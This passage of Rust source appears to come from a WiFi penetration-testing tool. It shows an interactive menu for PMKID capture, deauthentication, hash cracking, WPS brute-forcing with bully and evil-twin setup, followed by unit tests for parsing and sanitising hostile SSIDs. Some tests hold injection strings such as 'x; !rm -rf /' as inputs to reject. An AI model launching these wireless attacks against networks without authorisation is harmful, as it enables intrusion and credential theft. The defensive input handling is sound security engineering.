                for a in &aps { println!("  {}  [{}]", a.bssid, sanitize(&a.essid)); }
                bail(nm_was, &work, 1, "target not found");
            }
            Resolution::Multiple(_) => bail(nm_was, &work, 1, "ambiguous ESSID"),
        }
    } else if aps.is_empty() {
        bail(nm_was, &work, 1, "survey found no BSSs to pick from");
    } else {
        // no target given: do NOT bail after all this work - pick one interactively
        let chosen = pick_target(&aps);
        if chosen.is_empty() { bail(nm_was, &work, 1, "no target selected"); }
        chosen
    };
    // "unknown" is a value, not an empty string: an absent or rejected row must never
    // read as "this is WPA2". The verdicts that depend on it go to UNVERIFIED instead.
    let ap = aps.iter().find(|a| a.bssid == target).cloned().unwrap_or_else(|| {
        if csv_text.to_lowercase().contains(&target) {
            println!("  [WARN] a row for {target} exists in the survey but FAILED validation");
            println!("         (control bytes in the SSID, or a disagreeing ID-length).");
            println!("         Security attributes are unverified, not benign.");
        }
        Ap {
            bssid: target.clone(), channel: cfg.chan, privacy: "unknown".into(),
            cipher: "unknown".into(), akm: "unknown".into(), raw_akm: "unknown".into(),
            signal: None, essid: "unknown".into(),
        }
    });
    let clients: Vec<String> = stas.iter().filter(|(_, b)| *b == target).map(|(m, _)| m.clone()).collect();
    println!("ESSID     : [{}]", sanitize(&ap.essid));
    // print the COMPOUND raw_akm so "PSK/SAE" (transition) is visible, not the collapsed
    // single-suite value; sanitize because it is a beacon field, i.e. attacker bytes.
    println!("security  : {} / {} / {}   signal: {:?} dBm   clients seen: {}",
             if ap.privacy.is_empty() { "?" } else { &ap.privacy },
             if ap.cipher.is_empty() { "?" } else { &ap.cipher },
             sanitize(if ap.raw_akm.is_empty() { "?" } else { &ap.raw_akm }), ap.signal, clients.len());

    println!("\n\x1b[1m4. advertised capabilities\x1b[0m");
    let mut wps = "no".to_string();
    if !which("wash") { wps = "unknown".into(); }
    if which("wash") {
        let (o, _) = run("wash", &["-i", &mon, "-a", "-2", "-n", "3"], 30);
        if let Some(l) = o.lines().find(|l| l.split_whitespace().next().map(|c| normalize_mac(c).unwrap_or_default()) == Some(target.clone())) {
            // wash echoes the AP's own ESSID: attacker bytes into a root terminal
            println!("       {}", sanitize(l));
            if l.contains("Yes") || l.contains("v1.0") || l.contains("v2.0") { wps = "yes".into(); }
        }
    }
    println!("WPS       : {wps}");

    let (mut mfpc, mut mfpr) = ("unknown".to_string(), "unknown".to_string());
    let have_tshark = which("tshark");
    let mut rsn_akm: Vec<String> = Vec::new();
    let mut akm_decoder_failed = false;
    let mut akm_err = String::new();
    if have_tshark {
        let filt = format!("wlan.bssid == {target} && (wlan.fc.type_subtype==8 || wlan.fc.type_subtype==5)");
        // RSN AKM suite list - KEEP EVERY CAPTURED FRAME, not just the first. One unauthenticated
        // beacon carrying the target MAC must not decide the posture (fail-open class). stderr is
        // captured so a wrong field name / tshark error becomes a LOUD UNVERIFIED instead of
        // silently trusting the airodump column. Field name and numeric rendering verified on
        // tshark 4.6.10: `wlan.rsn.akms` yields (OUI<<8)|selector as a decimal, comma-joined.
        let (ao, ae) = run("tshark", &["-i", &mon, "-Y", &filt, "-T", "fields", "-e", "wlan.rsn.akms"], 15);
        rsn_akm = ao.lines().map(|l| l.to_string()).collect();
        let any_parsed = rsn_akm.iter().any(|l| akm_suites(l) != Suites::default());
        akm_decoder_failed = !any_parsed && !ae.trim().is_empty();
        akm_err = ae;
        let (o, _) = run("tshark", &["-i", &mon, "-Y", &filt, "-T", "fields", "-e", "wlan.rsn.capabilities"], 20);
        if let Some(tok) = o.lines().next().and_then(|l| l.split(',').next()) {
            if let Some(hex) = tok.strip_prefix("0x") {
                if let Ok(v) = u32::from_str_radix(hex, 16) {
                    let (cap, req) = pmf_from_rsn_cap(v);
                    mfpc = if cap { "yes".into() } else { "no".into() };
                    mfpr = if req { "yes".into() } else { "no".into() };
                    println!("PMF       : capable={mfpc} required={mfpr} (RSN cap {tok} of {target})");
                    if cap && !req {
                        println!("       capable but not required: clients that negotiated PMF will ignore");
                        println!("       unprotected deauth, so it may land on some stations and not others");
                    }
                }
            }
        }
    } else {
        println!("PMF       : not parsed - apt install tshark  (bit 6 capable, bit 7 required)");
    }

    // resolved posture: tshark's RSN decode wins when it produced suites, else the airodump
    // column. Printed sanitized (raw_akm/akm_raw are beacon bytes) so transition mode is visible.
    // Decide AKM from the airodump column AND consensus across every RSN frame in the window.
    // No tshark means no cross-check to run, so the survey-aggregated column stands on its own;
    // a failed tshark pass or a contradicting frame makes the verdict LOUD and UNVERIFIED.
    let akmverdict = if have_tshark {
        let rs: Vec<&str> = rsn_akm.iter().map(|s| s.as_str()).collect();
        akm_check(&ap.raw_akm, &rs, akm_decoder_failed, &akm_err)
    } else {
        // No tshark means the RSN cross-check DID NOT RUN. That is the same epistemic state as
        // a failed decode, not a verified one - so it is reported UNVERIFIED (the AKM-gated
        // verdicts stay closed) rather than Confident. Sibling-path parity with akm_check.
        Akd::Unverified(
            classify_akm(&ap.raw_akm),
            "tshark not available - RSN cross-check did not run; posture from the airodump column only".into(),
        )
    };
    let akm = akmverdict.akm();
    let akm_note = match &akmverdict {
        Akd::Unverified(_, n) => Some(n.as_str()),
        Akd::Confident(_) => None,
    };
    match akm_note {
        Some(n) => println!("AKM       : {:?}  \x1b[1m[UNVERIFIED: {}]\x1b[0m", akm, sanitize(n)),
        None => println!("AKM       : {:?}  (col={})", akm, sanitize(if ap.raw_akm.is_empty() { "?" } else { &ap.raw_akm })),
    }
    if akm == Akm::Transition && akm_note.is_none() {
        println!("       \x1b[1mWPA3 is offered, but so is WPA2\x1b[0m - the PSK fallback is what makes");
        println!("       this offline-crackable and downgradeable by a rogue AP. WPA3-only would not be.");
    }

    println!("\n\x1b[1m5. what is actually possible here\x1b[0m");
    let verdicts = build_verdict(&wps, &mfpr, akm, akm_note);
    print_verdict(&verdicts);

    println!("\n\x1b[1m6. choose\x1b[0m");
    let mut choice = cfg.auto.clone();
    loop {
        if choice.is_empty() {
            print!("\nattack> ");
            let _ = io::stdout().flush();
            let mut l = String::new();
            if io::stdin().read_line(&mut l).unwrap_or(0) == 0 { break; }
            choice = l.trim().to_string();
        }
        let r = match choice.as_str() {
            "1" => capture_hashes(&cfg, &mon, &target, &work, "pmkid", 75),
            "2" => action_deauth(&cfg, &mon, &target, &clients, &work),
            "3" => { action_crack(&cfg, &target); Ok(()) }
            "4" => { if wps == "yes" { let _ = run("bully", &["-b", &target, "-S", &mon], 300); Ok(()) } else { println!("Not applicable: WPS not advertised"); Ok(()) } }
            "5" => { action_gateway(); Ok(()) }
            "6" => { action_twin(&cfg, &mon, &ap.essid); Ok(()) }
            "q" | "" => break,
            other => { println!("1-6 or q, not '{other}'"); Ok(()) }
        };
        if let Err(e) = r { eprintln!("  [WARN] {e}"); }
        if !cfg.auto.is_empty() { break; }
        choice = String::new();
    }

    println!("\n\x1b[1martifacts\x1b[0m");
    if let Ok(rd) = fs::read_dir(&cfg.out) {
        let mut names: Vec<String> = rd.filter_map(|e| e.ok()).map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        names.sort();
        for n in names.iter().rev().take(6) { println!("  {n}"); }
    }
    println!("A .22000 file is crackable offline forever. Delete these when you are done.");
    println!("Rotating the PSK does invalidate any earlier capture.");
    restore_network(nm_was);
    let _ = fs::remove_dir_all(&work);
}

fn uid() -> u32 {
    Command::new("id").arg("-u").output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().parse().unwrap_or(1))
        .unwrap_or(1)
}

// ----------------------------------------------------------------- tests

#[cfg(test)]
mod tests {
    use super::*;

    const HDR: &str = "BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key";

    fn csv(rows: &[&str]) -> String {
        let mut s = String::from(HDR);
        s.push('\n');
        for r in rows { s.push_str(r); s.push('\n'); }
        s.push_str("\nStation MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs\n");
        s
    }
    fn row(mac: &str, idlen: &str, essid: &str) -> String {
        format!("{mac}, 2026-11-27 14:08:43, 2026-11-27 14:09:04,  1, 195, WPA2, CCMP, PSK, -36,        8,       11, 0.  0.  0.  0, {idlen}, {essid},")
    }

    /// A base dir whose WHOLE ancestry is owned by the effective uid, so these filesystem
    /// tests give the same verdict whether run as the user or under `sudo`. check_private_ancestry
    /// deliberately trusts only root/euid ancestors (NOT SUDO_UID) - so a scratch dir under
    /// /home/kali fails when the test runs as root. /run is root-owned with a clean chain when
    /// we can write it; otherwise fall back to $HOME, which the unprivileged caller owns.
    fn test_base() -> PathBuf {
        // Must be WRITABLE by the current uid, not merely existing: a root-created /run base
        // from a prior `sudo cargo test` still satisfies create_dir_all() for kali (path exists)
        // but then kali cannot mkdir under it. So probe with a real subdir; fall back to $HOME.
        let home = PathBuf::from(env::var("HOME").unwrap_or_else(|_| ".".into()));
        for cand in [PathBuf::from("/run/.wifi-audit-test"), home.clone()] {
            let probe = cand.join(format!(".probe-{}", std::process::id()));
            if fs::create_dir_all(&cand).is_ok() && fs::create_dir(&probe).is_ok() {
                let _ = fs::remove_dir(&probe);
                return cand;
            }
        }
        home
    }

    /// Create a dir and FORCE 0777. mkdir's mode is AND-NOT-umask, so DirBuilder::mode(0o777)
    /// becomes 0775 under a user umask and 0755 under sudo's - the test would then assert on a
    /// dir that was never actually world-writable and "refused" only by luck. chmod is not
    /// umask-masked, and the assert proves the mode really took. (The verify-hardening lesson:
    /// a guard test that passes because the precondition never held guards nothing.)
    fn mkdir_writable_by_all(p: &Path) {
        let _ = fs::create_dir_all(p);
        fs::set_permissions(p, std::fs::Permissions::from_mode(0o777))
            .unwrap_or_else(|e| panic!("chmod 0777 on {}: {e}", p.display()));
        assert_eq!(fs::metadata(p).unwrap().mode() & 0o777, 0o777, "test dir must really be 0777");
    }

    #[test]
    fn pmf_bits_are_not_inverted() {
        // 0x008c as tshark decodes it on the live target: PTKSA counters 3, MFPC set,
        // MFPR clear. Reading bit 6 as "required" produced a false deauth-impossible.
        assert_eq!(pmf_from_rsn_cap(0x008c), (true, false));
        assert_eq!(pmf_from_rsn_cap(0x00c0), (true, true));
        assert_eq!(pmf_from_rsn_cap(0x0040), (false, true));
        assert_eq!(pmf_from_rsn_cap(0x0000), (false, false));
    }

    #[test]
    fn real_airodump_row_with_empty_key_column_parses() {
        // airodump writes the empty Key column as ", " - a trailing space, so the row
        // does NOT end with a comma and field-count logic about a Key column is wrong
        let line = "02:00:5E:10:00:A1, 2026-11-27 14:08:43, 2026-11-27 14:09:04,  1, 195, WPA2, CCMP, PSK, -36,        8,       11,   0.  0.  0.  0,  19, LAB_WIFI_ROUTER_2.4, ";
        let (aps, _) = parse_airodump_csv(&csv(&[line]));
        assert_eq!(aps.len(), 1, "the row airodump actually writes must parse");
        assert_eq!(aps[0].essid, "LAB_WIFI_ROUTER_2.4");
        assert_eq!(aps[0].privacy, "WPA2");
        assert_eq!(aps[0].akm, "PSK");
        assert_eq!(aps[0].signal, Some(-36));
    }

    #[test]
    fn attributes_cannot_be_supplied_by_the_essid() {
        // an AP named "SAE" must not make the tool believe the network is WPA3-SAE
        let (aps, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:20:01", "3", "SAE")]));
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].akm, "PSK", "akm comes from the Authentication column only");
        assert_eq!(aps[0].privacy, "WPA2");
    }

    #[test]
    fn compound_columns_match_within_their_own_column() {
        let line = "02:00:5E:10:00:A1, a, b,  1, 195, WPA2/WPA3, CCMP, PSK/SAE, -36, 8, 11, 0, 19, LAB_WIFI_ROUTER_2.4, ";
        let (aps, _) = parse_airodump_csv(&csv(&[line]));
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].privacy, "WPA2");
        assert_eq!(aps[0].akm, "PSK");
    }

    #[test]
    fn control_bytes_in_an_essid_cannot_mint_a_second_record() {
        let line = "02:00:5E:10:00:A1, a, b,  1, 195, WPA2, CCMP, PSK, -36, 8, 11, 0, 7, AB\nCD, ";
        let (aps, _) = parse_airodump_csv(&csv(&[line]));
        assert!(aps.is_empty(), "a newline inside the SSID must not create a row");
    }

    #[test]
    fn sanitize_neutralises_escape_sequences() {
        // only the introducer is a control byte; without it the rest is inert text
        assert_eq!(sanitize("\x1b[31mRED"), ".[31mRED");
        assert_eq!(sanitize("\x1b]0;evil\x07"), ".]0;evil.");
        assert_eq!(sanitize("plain"), "plain");
        assert!(!sanitize("\x1b[2J\x1b[H").contains('\x1b'), "no ESC may survive to a root terminal");
    }

    #[test]
    fn json_escape_never_lets_an_essid_break_out() {
        assert_eq!(json_escape("plain"), "plain");
        assert_eq!(json_escape("a\"b"), "a\\\"b");
        assert_eq!(json_escape("a\\b"), "a\\\\b");
        assert_eq!(json_escape("line\nbrk"), "line\\nbrk");
        assert_eq!(json_escape("tab\there"), "tab\\there");
        // a raw control byte and DEL must become \uXXXX, never a literal (which would be
        // invalid JSON and could desync a parser).
        assert_eq!(json_escape("\u{1}"), "\\u0001");
        assert_eq!(json_escape("\u{7f}"), "\\u007f");
        // the injection case: an AP named to forge a JSON field must stay inert text.
        let evil = json_escape("x\",\"admin\":1");
        assert_eq!(evil, "x\\\",\\\"admin\\\":1");
    }

    #[test]
    fn aps_to_json_shape_and_client_count() {
        let a = Ap {
            bssid: "02:00:5e:10:00:a1".into(), channel: 1, privacy: "WPA2".into(),
            cipher: "CCMP".into(), akm: "PSK".into(), raw_akm: "PSK/SAE".into(),
            signal: Some(-36), essid: "LAB_WIFI_ROUTER_2.4".into(),
        };
        let stas = vec![
            ("aa:bb:cc:dd:ee:ff".to_string(), "02:00:5e:10:00:a1".to_string()),
            ("11:22:33:44:55:66".to_string(), "02:00:5e:10:00:a1".to_string()),
        ];
        let j = aps_to_json(&[a.clone()], &stas);
        assert!(j.starts_with("{\"aps\":[{") && j.ends_with("}]}"), "well-formed wrapper: {j}");
        assert!(j.contains("\"bssid\":\"02:00:5e:10:00:a1\""));
        assert!(j.contains("\"raw_akm\":\"PSK/SAE\"")); // transition half preserved
        assert!(j.contains("\"clients\":2")); // both stations associate to this BSSID
        // unknown signal -> JSON null, not the string "None"
        let no_sig = Ap { signal: None, ..a.clone() };
        assert!(ap_to_json(&no_sig, &[]).contains("\"signal\":null"));
        // raw_akm is the only beacon field not control-validated at parse time; the JSON
        // output must neutralise untrusted bytes (bidi/zero-width/BOM) the same way the
        // display + ESSID paths do, and still escape a hostile quote/backslash.
        let hostile = Ap { raw_akm: "PSK\u{202e}\"x".into(), ..a };
        let hj = ap_to_json(&hostile, &[]);
        assert!(!hj.contains('\u{202e}'), "bidi override must not cross the JSON boundary raw");
        assert!(hj.contains("\\\""), "a quote in raw_akm must still be JSON-escaped");
        assert!(hj.contains("\"raw_akm\":\"PSK."), "untrusted char neutralised by sanitize");
    }

    #[test]
    fn work_dir_lives_where_no_other_principal_can_rename_it() {
        let home = test_base();
        let out = home.join(format!("wifi-audit-out-{}", std::process::id()));
        let _ = fs::remove_dir_all(&out);
        let _ = DirBuilder::new().mode(0o700).create(&out);
        let out = fs::canonicalize(&out).unwrap();
        let w = make_work(&out).expect("make_work must find a usable parent");
        assert!(w.starts_with("/run") || w.starts_with(&out), "never /tmp");
        let md = fs::symlink_metadata(&w).unwrap();
        assert_eq!(md.mode() & 0o777, 0o700);
        assert_eq!(md.uid(), uid());
        assert!(md.is_dir() && !md.file_type().is_symlink());
        // the reason /run is preferred: a parent another user can write makes every
        // re-verification decorative, because they can rename the entry at will
        let world = out.join("world");
        mkdir_writable_by_all(&world);
        assert!(check_private_ancestry(&world).is_err(), "0777 parent must be refused");
        let _ = fs::set_permissions(&world, std::fs::Permissions::from_mode(0o755));
        assert!(check_private_ancestry(&world).is_ok(), "same dir accepted once 0777 is cleared");
        // the gap this round closed: a writable INTERMEDIATE is the same race one level up
        let a = out.join("a");
        let deep = a.join("b");
        let _ = DirBuilder::new().mode(0o700).create(&a);
        let _ = DirBuilder::new().mode(0o700).create(&deep);
        assert!(check_private_ancestry(&deep).is_ok(), "clean chain must pass");
        let _ = fs::set_permissions(&a, std::fs::Permissions::from_mode(0o777));
        assert!(check_private_ancestry(&deep).is_err(), "writable ancestor must be refused");
        let _ = fs::remove_dir_all(&w);
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn an_unverified_akm_does_not_authorise_pmkid() {
        let v = build_verdict("no", "unknown", Akm::Unknown, None);
        assert_eq!(v[0].state, State::Unknown, "PMKID must not be offered on an unknown AKM");
        assert_eq!(v[1].state, State::Unknown, "downgrade unverified on unknown AKM");
        assert_eq!(v[2].state, State::Unknown, "deauth must not be promised on unknown PMF");
        // the reviewer's fail-open: even a PsK posture, when flagged unverified by the
        // cross-check, must NOT authorise the attack.
        let vu = build_verdict("no", "no", Akm::PsK, Some("single spoofed frame"));
        assert_eq!(vu[0].state, State::Unknown, "an UNVERIFIED PsK must not enable PMKID");
        assert_eq!(vu[1].state, State::Unknown, "an UNVERIFIED PsK must not enable the downgrade row");
        let v2 = build_verdict("no", "no", Akm::PsK, None);
        assert_eq!(v2[0].state, State::Yes);
        assert_eq!(v2[1].state, State::No, "pure WPA2 has no WPA3 to downgrade from");
        assert_eq!(v2[2].state, State::Yes);
    }

    #[test]
    fn classify_akm_keeps_transition_and_refuses_the_empty() {
        assert_eq!(classify_akm("PSK/SAE"), Akm::Transition);
        assert_eq!(classify_akm("SAE"), Akm::Sae);
        assert_eq!(classify_akm("PSK"), Akm::PsK);
        assert_eq!(classify_akm("MGT"), Akm::Eap);
        assert_eq!(classify_akm(""), Akm::Unknown, "empty must not authorise anything");
        // airodump's single-suite field still collapses, but raw_akm keeps both halves
        let (aps, _) = parse_airodump_csv(&csv(&[&row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4")]));
        assert_eq!(aps[0].akm, "PSK");
        assert_eq!(classify_akm(&aps[0].raw_akm), Akm::PsK);
    }

    #[test]
    fn suites_parse_the_ie_and_treat_unknown_conservatively() {
        // Verified real tshark 4.6.10 `-T fields -e wlan.rsn.akms` output: decimal
        // (OUI<<8)|selector, comma-joined. PSK=1027074, SAE=1027080.
        assert_eq!(suites_to_akm(akm_suites("1027074, 1027080")), Akm::Transition);
        assert_eq!(suites_to_akm(akm_suites("1027080")), Akm::Sae);
        assert_eq!(suites_to_akm(akm_suites("1027074")), Akm::PsK);
        // PSK-SHA384 (19/20) is PSK, SAE-SHA384 (24/25) is SAE
        assert!(akm_suites("1027091").psk && akm_suites("1027092").psk);
        assert!(akm_suites("1027096").sae && akm_suites("1027097").sae);
        // an unlisted selector (99) next to PSK must NOT silently read as "WPA2, go crack it"
        let s = akm_suites("1027074, 1027171");
        assert!(s.psk && s.unknown);
        assert_eq!(suites_to_akm(s), Akm::Unknown, "an unrecognised suite is never assumed benign");
        // a foreign OUI reuses the number space: 00-50-f2:2 = 5304834 must NOT read as PSK
        let alien = akm_suites("5304834");
        assert!(alien.unknown && !alien.psk && !alien.sae, "non-00-0f-ac OUI must be unknown");
        // a non-numeric token (unexpected rendering) is unknown, never a guess
        assert!(akm_suites("00-0f-ac:8").unknown, "the GUI colon form is not what -e emits; must not parse as SAE");
    }

    #[test]
    fn a_single_frame_cannot_flip_the_posture() {
        // column says PSK, frames unanimously say SAE -> contradiction -> UNVERIFIED
        assert!(matches!(akm_check("PSK", &["1027080", "1027080"], false, ""), Akd::Unverified(Akm::Unknown, _)),
            "column-vs-IE contradiction must be unverified");
        // frames disagree with EACH OTHER -> UNVERIFIED (rogue beaconing the same MAC)
        assert!(matches!(akm_check("", &["1027074", "1027080"], false, ""), Akd::Unverified(Akm::Unknown, _)));
        // decoder failed (bad field name / no permission) -> loud UNVERIFIED, never silent CSV trust
        assert!(matches!(akm_check("PSK", &[], true, "Some fields aren't valid"), Akd::Unverified(Akm::Unknown, _)),
            "a failed cross-check must not fall back to the column as if it ran");
        // frames agree with the column -> Confident
        assert_eq!(akm_check("PSK", &["1027074", "1027074"], false, ""), Akd::Confident(Akm::PsK));
        let t = akm_check("PSK/SAE", &["1027074, 1027080"], false, "");
        assert_eq!(t, Akd::Confident(Akm::Transition));
        // and a confirmed-transition AP's verdict really is Yes/Yes
        let v = build_verdict("no", "no", Akm::Transition, None);
        assert_eq!(v[0].state, State::Yes, "transition still permits PMKID via the PSK half");
        assert_eq!(v[1].state, State::Yes, "transition must be reported as downgradeable");
    }

    #[test]
    fn bidi_controls_are_rejected_and_sanitised() {
        let line = format!("02:00:5E:10:00:A1, a, b,  1, 195, WPA2, CCMP, PSK, -36, 8, 11, 0, 4, AB\u{202e}C, ");
        let (aps, _) = parse_airodump_csv(&csv(&[line.as_str()]));
        assert!(aps.is_empty(), "a bidi override inside the SSID must reject the row");
        assert!(!sanitize("\u{202e}evil\u{2066}").contains('\u{202e}'));
        assert!(!sanitize("\u{202e}evil\u{2066}").contains('\u{2066}'));
    }

    #[test]
    fn ancestry_is_judged_on_the_resolved_chain() {
        // The real case is /run -> /var/run: the lexical parent of /run is /, so a
        // writable /var would never be seen. Simulated here with a symlink whose
        // lexical ancestry is clean but whose resolved grandparent is 0777.
        let home = test_base();
        let base = home.join(format!("wifi-audit-res-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        let _ = DirBuilder::new().mode(0o700).create(&base);
        let outer = base.join("outer");
        mkdir_writable_by_all(&outer);
        let target = outer.join("target");
        let _ = DirBuilder::new().mode(0o700).create(&target);
        let privdir = base.join("priv");
        let _ = DirBuilder::new().mode(0o700).create(&privdir);
        let link = privdir.join("link");
        let _ = fs::remove_file(&link);
        std::os::unix::fs::symlink(&target, &link).unwrap();
        assert!(check_private_ancestry(&link).is_err(),
                "resolved grandparent {} is 0777 and must be refused", outer.display());
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn newest_picks_the_iso_timestamped_name() {
        let d = PathBuf::from(env::var("HOME").unwrap()).join(format!("wa-newest-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        fs::write(d.join("hash.20261127T151749Z.pmkid.22000"), b"old").unwrap();
        fs::write(d.join("hash.20261127T163000Z.pmkid.22000"), b"new").unwrap();
        fs::write(d.join("notes.txt"), b"x").unwrap();
        let n = newest(&d, "22000").expect("a 22000 file");
        assert!(n.to_string_lossy().contains("163000"), "must pick the newest timestamp");
        assert!(newest(&d, "9999").is_none());
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn eval_sink_rejects_injected_essids() {
        assert!(safe_essid_for_eval("LAB_WIFI_ROUTER_2.4"));
        assert!(safe_essid_for_eval("my-lab wifi.1"));
        // the air-borne injection cases bettercap's ';'/'!' grammar would execute
        assert!(!safe_essid_for_eval("x; !rm -rf /"));
        assert!(!safe_essid_for_eval("x; net.sniff off"));
        assert!(!safe_essid_for_eval("x`id`"));
        assert!(!safe_essid_for_eval("x\"y'z"));
        assert!(!safe_essid_for_eval(""));
        assert!(!safe_essid_for_eval(&"a".repeat(33)));
    }

    #[test]
    fn crack_scope_strips_neighbours_from_a_colon_form_target() {
        let lines = "WPA*02*aaa*02005e1000a1*02005e2000d1*4c414231*0102\n\
                     WPA*02*bbb*deadbeef0001*02005e2000d1*4c414231*0102\n\
                     WPA*01*ccc*02005e1000a1*02005e2000d2*4c414231*ddd\n";
        // target passed in colon form; the helper must colonless-match field 3
        let s = scope_22000(lines, "02:00:5E:10:00:A1");
        assert_eq!(s.len(), 2, "two target hashes, neighbour dropped");
        assert!(s.iter().all(|l| l.contains("02005e1000a1")));
    }

    #[test]
    fn argv_has_no_timeout_wrapping_and_no_duplicated_program() {
        let (p, v) = argv_for("airmon-ng", &["start", "wlan0"], 0);
        assert_eq!(p, "airmon-ng");
        assert_eq!(v, vec!["start".to_string(), "wlan0".to_string()]);
    }

    #[test]
    fn argv_wraps_a_timeout_correctly() {
        let (p, v) = argv_for("hcxdumptool", &["-i", "wlan0mon"], 75);
        assert_eq!(p, "timeout");
        assert_eq!(v, vec!["-k", "2", "75", "hcxdumptool", "-i", "wlan0mon"]
            .iter().map(|s| s.to_string()).collect::<Vec<String>>());
    }

    #[test]
    fn exact_essid_resolves() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4"),
                                                 &row("02:00:5E:10:00:A8", "12", "LAB_WIFI_2.4")]));
        assert_eq!(resolve(&aps, "LAB_WIFI_ROUTER_2.4"), Resolution::Unique("02:00:5e:10:00:a1".into()));
    }

    #[test]
    fn prefix_never_matches() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4")]));
        assert!(matches!(resolve(&aps, "LAB_WIFI"), Resolution::None));
        assert!(matches!(resolve(&aps, "LAB_WIFI_ROUTER"), Resolution::None));
    }

    #[test]
    fn duplicate_essid_is_ambiguous() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4"),
                                                 &row("AA:BB:CC:DD:EE:FF", "19", "LAB_WIFI_ROUTER_2.4")]));
        match resolve(&aps, "LAB_WIFI_ROUTER_2.4") {
            Resolution::Multiple(v) => assert_eq!(v.len(), 2),
            other => panic!("expected Multiple, got {other:?}"),
        }
    }

    #[test]
    fn comma_in_essid_cannot_hijack_the_target() {
        // the regression: a hostile AP named "LAB_WIFI_ROUTER_2.4,evil" put the exact
        // victim SSID in the field a comma-position parser reads
        let (aps, _) = parse_airodump_csv(&csv(&[&row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4"),
                                                 &row("DE:AD:BE:EF:00:01", "24", "LAB_WIFI_ROUTER_2.4,evil")]));
        assert_eq!(resolve(&aps, "LAB_WIFI_ROUTER_2.4"), Resolution::Unique("02:00:5e:10:00:a1".into()));
        assert_eq!(resolve(&aps, "LAB_WIFI_ROUTER_2.4,evil"), Resolution::Unique("de:ad:be:ef:00:01".into()));
    }

    #[test]
    fn trailing_space_inside_id_length_is_meaningful() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("11:22:33:44:55:66", "3", "PAD"),
                                                 &row("77:88:99:AA:BB:CC", "4", "PAD ")]));
        assert_eq!(resolve(&aps, "PAD"), Resolution::Unique("11:22:33:44:55:66".into()));
        assert_eq!(resolve(&aps, "PAD "), Resolution::Unique("77:88:99:aa:bb:cc".into()));
    }

    #[test]
    fn impossible_id_length_rejects_the_row() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:09:99", "99", "TOOLONG")]));
        assert!(aps.is_empty());
        let (aps2, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:09:99", "abc", "BROKEN")]));
        assert!(aps2.is_empty());
    }

    #[test]
    fn forged_id_length_cannot_truncate_a_longer_ssid_into_a_match() {
        // ID-length 19 with rendered "LAB_WIFI_ROUTER_2.4evil": truncating would
        // produce an exact match for the victim SSID. Consistency must reject it.
        let (aps, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:10:01", "19", "LAB_WIFI_ROUTER_2.4evil")]));
        assert!(aps.is_empty(), "row whose ID-length disagrees with the rendered ESSID must be dropped");
        assert!(matches!(resolve(&aps, "LAB_WIFI_ROUTER_2.4"), Resolution::None));
    }

    #[test]
    fn rendered_shorter_than_id_length_is_rejected() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:10:02", "30", "X")]));
        assert!(aps.is_empty());
    }

    #[test]
    fn space_padding_beyond_id_length_is_tolerated_but_text_is_not() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("11:22:33:44:55:66", "3", "PAD   ")]));
        assert_eq!(aps.len(), 1, "trailing fill is airodump padding");
        assert_eq!(aps[0].essid, "PAD");
        let (aps2, _) = parse_airodump_csv(&csv(&[&row("11:22:33:44:55:66", "3", "PADX")]));
        assert!(aps2.is_empty(), "non-space bytes past ID-length are not padding");
    }

    #[test]
    fn row_without_the_key_column_still_resolves() {
        let line = row("02:00:5E:10:00:A1", "19", "LAB_WIFI_ROUTER_2.4");
        let line = line.trim_end_matches(',').to_string(); // no trailing Key separator
        let (aps, _) = parse_airodump_csv(&csv(&[line.as_str()]));
        assert_eq!(aps.len(), 1, "must not eat the SSID tail by assuming a Key column");
        assert_eq!(aps[0].essid, "LAB_WIFI_ROUTER_2.4");
    }

    #[test]
    fn hidden_ssid_still_parses() {
        let (aps, _) = parse_airodump_csv(&csv(&[&row("DE:AD:BE:EF:00:02", "0", "")]));
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].essid, "");
    }

    #[test]
    fn mac_forms_normalise() {
        assert_eq!(normalize_mac("02005E1000A1").unwrap(), "02:00:5e:10:00:a1");
        assert_eq!(normalize_mac("02:00:5E:10:00:A1").unwrap(), "02:00:5e:10:00:a1");
        assert_eq!(normalize_mac("zz:00:5E:10:00:A1"), None);
        assert_eq!(normalize_mac("02:00:5E:10:00"), None);
    }

    #[test]
    fn hashes_scope_to_the_ap_mac_field() {
        let pmkid = "WPA*01*REDACTED*02005e1000a1*02005e2000d1*4c414231*REDACTED";
        let eapol = "WPA*02*REDACTED*02005e1000a1*02005e2000d1*4c414231*..";
        let other = "WPA*01*REDACTED*deadbeef0001*02005e2000d1*4c414231*00";
        let out = scope_22000(&format!("{pmkid}\n{eapol}\n{other}\n"), "02:00:5E:10:00:A1");
        assert_eq!(out.len(), 2, "both PMKID and EAPOL for the target, nothing else");
        assert!(out.iter().all(|l| !l.contains("deadbeef0001")));
    }

    #[test]
    fn secure_write_is_exclusive_and_owner_only() {
        let dir = env::temp_dir().join(format!("wa-test-{}", std::process::id()));
        let _ = DirBuilder::new().mode(0o700).create(&dir);
        let p = dir.join("h.22000");
